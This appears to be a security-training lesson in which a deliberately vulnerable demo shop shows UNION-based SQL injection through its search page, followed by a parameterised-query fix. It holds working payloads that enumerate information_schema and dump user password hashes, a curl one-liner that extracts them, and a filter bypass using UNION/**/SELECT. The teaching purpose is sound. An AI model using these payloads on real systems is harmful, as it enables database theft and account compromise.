---
id: sqli-union-enumeration
category: A03
vulnerability: SQL injection
title: Walking the database with UNION
target: shop
entry: search
modes: vulnerable, naive, fixed
order: 30
cwe: CWE-89
severity: 4
severity_reason: Dumps the whole database through the search page
guide-1-field: q
guide-1-submit: default
guide-2-field: q
guide-2-submit: default
guide-3-field: q
guide-3-submit: default
guide-4-field: q
guide-4-submit: default
guide-5-field: q
guide-5-submit: default
guide-6-field: q
guide-6-submit: default
guide-7-field: q
guide-7-submit: default
guide-9-field: q
guide-9-submit: default
guide-10-field: q
guide-10-submit: default
guide-1-why: The `'` closes the search string in `LIKE '%...%'`, and `-- -` comments out the rest. `ORDER BY 3` only works if the query has at least three columns.
guide-2-why: `ORDER BY 4` fails, so the query has exactly three columns: a UNION must select three too.
guide-3-why: `UNION SELECT` appends our own row to the product list: the version and the database account appear in the page's own table, where a product name and description would be.
guide-4-why: `information_schema.schemata` lists every database the shop's account can see, one row each.
guide-5-why: `information_schema.tables`, filtered to `database()`, lists the tables of the shop's own database.
guide-6-why: `information_schema.columns` lists the columns of `users` and their types, so we know what to select next.
guide-7-why: Now the data itself: every username and its password hash, shown as products by the shop's own search page.
guide-8-why: The same UNION from the attacker box: `grep` picks the username and hash cells out of the result table, and `sed` puts a space between them.
guide-9-why: The naive fix deletes the words `union select` from the input, so what is left is a broken query: "Search is unavailable right now."
guide-10-why: MySQL reads a comment `/**/` between two words as whitespace. The filter looks for `union select` with a space and misses it, and the database still runs the UNION.
cheatsheet: https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html
source: shop/src/variants/sqli-union-enumeration
---

## What

The Nordvik shop has a **Search** page: you type a word and it lists the products whose name
contains it, as rows of name, description and price. Behind it is one SQL query, and the search
text is pasted into it.

The page prints every row the query returns. That is all an attacker needs. A SQL `UNION` glues the
rows of a second query onto the first, so the page lists *any table's* rows next to the products.
This is **UNION-based SQL injection**, and it is how an attacker reads a database they know nothing
about, one question at a time: the version, the databases, the tables, the columns, and then the data.

## Demo

**1. Vulnerable.** First a normal search: type `wool` in *Search products* and press Search. One
product comes back. Now break the query, and count its columns. A `UNION` only works when both queries
have the same number of columns, and `ORDER BY n` fails when column `n` does not exist. Three works:

```victim
x' ORDER BY 3 -- -
```

The page says "No products match." (the query ran, nothing is called `x`). Four fails:

```victim
x' ORDER BY 4 -- -
```

"Search is unavailable right now." The query has **three columns**. Now add our own row. What is the
database, and who are we?

```victim
x' UNION SELECT @@version, 0, user() -- -
```

One row: the MySQL version in the name column and `shop@10.68.0.…` (the account the shop connects
with) in the description. Which databases are there?

```victim
x' UNION SELECT schema_name, 0, 'database' FROM information_schema.schemata -- -
```

`information_schema` is MySQL's own catalogue of everything it holds. The shop's own database is `nordvik`, and `nordvik_a02` sits beside it, where the A02 lessons keep their password tables: a real server holds several schemas. Next, the tables of the shop's database:

```victim
x' UNION SELECT table_name, 0, 'table' FROM information_schema.tables WHERE table_schema = database() -- -
```

`categories`, `orders`, `products` and `users`. The columns of `users`, with their types:

```victim
x' UNION SELECT column_name, 0, column_type FROM information_schema.columns WHERE table_schema = database() AND table_name = 'users' -- -
```

`username`, `email`, `password_hash` (`char(32)`: an unsalted MD5 hash) and `role`. Now the data itself:

```victim
x' UNION SELECT username, 0, password_hash FROM users -- -
```

The list shows the users with their hashes, among them `admin` with
`fa19d0b2cf866d5eb316667e61745a6e`, and "Showing 1–6 of 8". Press **Next** for the rest of the users.

**2. The same attack from the attacker box.** One command dumps the whole table; it pulls the
username and the hash out of the page's rows:

```attacker-terminal
curl -s -G http://shop:3000/v/sqli-union-enumeration/vulnerable/search --data-urlencode "q=x' UNION SELECT username, 0, password_hash FROM users -- -" | grep -oE '[a-z.]+</td><td class="cell-clip muted-cell">[0-9a-f]{32}' | sed -E 's/<\/td><td[^>]*>/ /'
```

**3. Naive fix.** Switch to *Naive fix* (press `2`) and try the version payload again:

```victim
x' UNION SELECT @@version, 0, user() -- -
```

"Search is unavailable right now." The shop now strips the words `union select`, so the query is
broken. But SQL lets a comment sit between two words:

```victim
x' UNION/**/SELECT username, 0, password_hash FROM users -- -
```

The filter does not see `union select` any more, MySQL reads `UNION/**/SELECT` as the same thing,
and the hashes are back.

**4. Fixed.** Switch to *Fixed* (press `3`) and try the payloads: each one is only a word nobody
sells, "No products match." `wool` still finds the blanket.

## Why

This is the line in `vulnerable.ts` that builds the query:

```ts
const sql = `SELECT name, price_sek, description FROM products WHERE name LIKE '%${q}%' ORDER BY name`;
```

With `x' UNION SELECT @@version, 0, user() -- -`, the database receives:

```sql
SELECT name, price_sek, description FROM products WHERE name LIKE '%x' UNION SELECT @@version, 0, user() -- -%' ORDER BY name
```

- The `'` after `x` closes the string. `UNION SELECT …` is a second query whose three columns line up
  with the first's (hence the `ORDER BY` count and the `0` standing in for the price).
- `-- -` starts a comment, so the rest of the line is ignored: the closing `%'` of the `LIKE`
  and the `ORDER BY name`. Without it the query would not parse.
- The first search, `x`, matches no product, so only the injected rows are listed. Column types must be
  compatible, which is why the numbers sit in the price column.
- `information_schema` is readable by every account, so the attacker needs no prior knowledge of
  the schema: it lists itself.
- The page prints the cells exactly as the database returned them. Nothing on the page would tell the
  shop's own code that these rows are not products.

## Fix

One change, in `fixed.ts`:

```ts
const SQL = "SELECT name, price_sek, description FROM products WHERE name LIKE CONCAT('%', ?, '%') ORDER BY name";
const [rows] = await db.execute(SQL, [q]);
```

- **Bind the value.** `db.execute` sends the query text and the search text separately. The text
  can contain quotes, `UNION` or `--`: it is only ever the string to look for, and the `%` wildcards
  are added by the query, not by the input.

**Why the naive fix failed.** It rewrites the input and still concatenates it:

- `UNION/**/SELECT`, `UNION ALL SELECT` and a doubled word (`UNIOUNION SELECTN SELECT`: the filter
  strips once, and what is left is `UNION SELECT`) all get through. The filter already ignores case
  and line breaks, and still loses. Each fix invites the next trick;
- a filter has to know every spelling the database accepts, and the database's parser is the only
  thing that does;
- the query is still built from the input, so the injection is still there.

Parameters remove the reason the attack worked, so there is no list of tricks to keep up with.

The diff below is the real change between the vulnerable and the fixed code:

## Recap

- Never build SQL by concatenating input. Bind it as a parameter, wildcards and all.
- Whatever a query returns is shown to the user, so an injection can read any table the shop's
  database account can read. Give that account the minimum it needs.
- Don't try to rewrite input into safe input (`union select`, comments, doubled words): the filter never
  catches up with the database's parser.
- Weakness: [CWE-89: Improper Neutralization of Special Elements used in an SQL Command](https://cwe.mitre.org/data/definitions/89.html).
- Further reading: the [OWASP SQL Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html).
